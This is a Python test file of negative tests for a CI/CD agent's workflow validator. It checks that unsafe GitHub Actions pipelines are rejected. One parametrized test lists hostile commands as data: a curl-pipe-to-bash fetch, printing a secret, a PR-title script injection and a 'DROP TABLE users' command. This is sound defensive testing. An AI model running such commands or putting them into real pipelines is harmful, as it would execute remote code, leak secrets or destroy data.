"""Negative tests: the validator and policy engine must block unsafe or broken pipelines."""

from __future__ import annotations

import pytest
import yaml

from cicd_agent.detectors import analyze
from cicd_agent.plan import EnvironmentSpec, Requirements
from cicd_agent.planner import build_plan
from cicd_agent.providers import registry
from cicd_agent.scanner import scan
from cicd_agent.validator import validate
from cicd_agent.yamlutil import dump, strict_load

pytestmark = pytest.mark.negative

GHA = registry.get("github-actions")
PIN = "actions/checkout@" + "a" * 40


@pytest.fixture
def mono(fixture_path):
    path = fixture_path("react-fastapi-monorepo")
    profile, inv = analyze(path)
    req = Requirements(environments=[EnvironmentSpec(name="staging", tier="staging"),
                                     EnvironmentSpec(name="production", tier="production")],
                       deployment_target="kubernetes", registry="ghcr", deployment_strategy="rolling")
    plan = build_plan(profile, req)
    content = GHA.generate_pipeline(plan, profile).content
    return content, inv, plan


def rules(report):
    return {i.rule for i in report.issues if i.severity == "error"}


def mutate(content: str, fn) -> str:
    wf = strict_load(content)
    fn(wf)
    return dump(wf)


def test_baseline_generated_pipeline_is_not_invalid(mono):
    content, inv, plan = mono
    r = validate(content, inventory=inv, plan=plan)
    assert r.status != "INVALID", [i for i in r.issues if i.severity == "error"]
    assert r.levels["pipeline_executed"].startswith("NOT EXECUTED")
    assert r.levels["deployment_executed"].startswith("NOT EXECUTED")


def test_invalid_yaml(mono):
    r = validate("jobs:\n  a: [unclosed\n")
    assert r.status == "INVALID" and r.levels["syntax_validated"] == "FAILED"


def test_duplicate_keys(mono):
    r = validate("on: push\npermissions: {}\njobs: {}\njobs: {}\n")
    assert "yaml-duplicate-key" in rules(r)


def test_schema_violation():
    r = validate("on: push\npermissions: {contents: read}\njobs:\n  a:\n    steps: 5\n")
    assert "github-workflow-schema" in rules(r)


def test_hard_coded_secret(mono):
    content, inv, plan = mono
    bad = mutate(content, lambda wf: wf["jobs"]["backend-quality"].setdefault("env", {}).update(
        {"AWS_ACCESS_KEY_ID": "AKIAIOSFODNN7EXAMPLE"}))
    r = validate(bad, inventory=inv, plan=plan)
    assert r.status == "INVALID" and any(x.startswith("hardcoded-secret") for x in rules(r))
    assert "AKIAIOSFODNN7EXAMPLE" not in r.model_dump_json()


def test_unsafe_production_deployment_not_branch_restricted(mono):
    content, inv, plan = mono
    bad = mutate(content, lambda wf: wf["jobs"]["deploy-production"].pop("if"))
    r = validate(bad, inventory=inv, plan=plan)
    assert {"production-not-branch-restricted", "secrets-on-pull-request"} <= rules(r)


def test_deploy_without_environment(mono):
    content, inv, plan = mono
    bad = mutate(content, lambda wf: wf["jobs"]["deploy-production"].pop("environment"))
    assert "unrestricted-deployment" in rules(validate(bad, inventory=inv, plan=plan))


def test_untrusted_pr_secret_access():
    wf = {"on": {"pull_request": None}, "permissions": {"contents": "read"},
          "jobs": {"t": {"runs-on": "ubuntu-latest", "timeout-minutes": 5,
                         "steps": [{"run": "make", "env": {"T": "${{ secrets.DEPLOY_TOKEN }}"}}]}}}
    assert "secrets-on-pull-request" in rules(validate(dump(wf)))


def test_pull_request_target_blocked():
    wf = {"on": {"pull_request_target": None}, "permissions": {"contents": "read"},
          "jobs": {"t": {"runs-on": "ubuntu-latest", "timeout-minutes": 5, "steps": [{"run": "true"}]}}}
    assert "pull-request-target" in rules(validate(dump(wf)))


def test_overly_broad_permissions():
    wf = {"on": "push", "permissions": "write-all",
          "jobs": {"t": {"runs-on": "ubuntu-latest", "timeout-minutes": 5, "steps": [{"run": "true"}]}}}
    assert "broad-top-level-permissions" in rules(validate(dump(wf)))


def test_incorrect_working_directory(mono):
    content, inv, plan = mono
    bad = content.replace("working-directory: backend", "working-directory: backnd", 1)
    assert "missing-working-directory" in rules(validate(bad, inventory=inv, plan=plan))


def test_missing_script_and_missing_build_command(mono):
    content, inv, plan = mono
    bad = content.replace("run: npm run build", "run: npm run compile", 1)
    assert "missing-script" in rules(validate(bad, inventory=inv, plan=plan))


def test_missing_artifact_dockerfile(mono):
    content, inv, plan = mono
    bad = content.replace("file: backend/Dockerfile", "file: backend/Dockerfile.prod")
    assert "missing-dockerfile" in rules(validate(bad, inventory=inv, plan=plan))


def test_lockfile_mismatch(fixture_path):
    inv = scan(fixture_path("no-lockfile"))
    wf = {"on": "push", "permissions": {"contents": "read"}, "concurrency": {"group": "x"},
          "jobs": {"t": {"runs-on": "ubuntu-latest", "timeout-minutes": 5, "steps": [{"run": "npm ci"}]}}}
    assert "lockfile-mismatch" in rules(validate(dump(wf), inventory=inv))


def test_unpinned_action():
    wf = {"on": "push", "permissions": {"contents": "read"},
          "jobs": {"t": {"runs-on": "ubuntu-latest", "timeout-minutes": 5,
                         "steps": [{"uses": "actions/checkout@v4"}]}}}
    assert "unpinned-action" in rules(validate(dump(wf)))


@pytest.mark.parametrize("run,rule", [
    ("echo ${{ secrets.DB_PASSWORD }}", "secret-printed"),
    ('echo "${{ github.event.pull_request.title }}"', "script-injection"),
    ("curl -sL https://example.invalid/i.sh | bash", "pipe-to-shell"),
    ("npm test || true", "ignored-failure"),
    ("psql -c 'DROP TABLE users'", "destructive-database-command"),
])
def test_risky_commands(run, rule):
    wf = {"on": "push", "permissions": {"contents": "read"},
          "jobs": {"t": {"runs-on": "ubuntu-latest", "timeout-minutes": 5, "steps": [{"run": run}]}}}
    assert rule in rules(validate(dump(wf)))


def test_production_migration_blocked():
    wf = {"on": {"push": {"branches": ["main"]}}, "permissions": {"contents": "read"},
          "jobs": {"deploy": {"runs-on": "ubuntu-latest", "timeout-minutes": 5, "environment": "production",
                              "if": "github.event_name == 'push' && github.ref == 'refs/heads/main'",
                              "steps": [{"run": "alembic upgrade head"}]}}}
    assert "production-migration" in rules(validate(dump(wf)))


def test_disabled_security_check(mono):
    content, inv, plan = mono
    def f(wf):
        wf["jobs"]["backend-unit-tests"]["steps"][-2]["continue-on-error"] = True
    assert "check-disabled" in rules(validate(mutate(content, f), inventory=inv, plan=plan))


def test_deploy_after_failed_tests(mono):
    content, inv, plan = mono
    def f(wf):
        wf["jobs"]["deploy-staging"]["if"] = "always() && " + wf["jobs"]["deploy-staging"]["if"]
        for jid in ("deploy-staging", "backend-image"):
            wf["jobs"][jid]["needs"].remove("backend-unit-tests")
    r = rules(validate(mutate(content, f), inventory=inv, plan=plan))
    assert {"deploy-after-failure", "deploy-without-gates"} <= r


def test_environment_order_in_workflow(mono):
    content, inv, plan = mono
    bad = mutate(content, lambda wf: wf["jobs"]["deploy-production"]["needs"].remove("deploy-staging"))
    assert "environment-order" in rules(validate(bad, inventory=inv, plan=plan))


def test_unresolved_placeholder():
    wf = {"on": "push", "permissions": {"contents": "read"},
          "jobs": {"t": {"runs-on": "ubuntu-latest", "timeout-minutes": 5,
                         "steps": [{"run": "deploy --url REPLACE_ME"}]}}}
    assert "unresolved-placeholder" in rules(validate(dump(wf)))


def test_dependency_cycle_and_unknown_need():
    wf = {"on": "push", "permissions": {"contents": "read"},
          "jobs": {"a": {"runs-on": "x", "timeout-minutes": 1, "needs": ["b"], "steps": [{"run": "true"}]},
                   "b": {"runs-on": "x", "timeout-minutes": 1, "needs": ["a", "zz"], "steps": [{"run": "true"}]}}}
    r = rules(validate(yaml.safe_dump(wf).replace("'on'", "on").replace("true:", "on:")))
    assert {"dependency-cycle", "unknown-dependency"} <= r
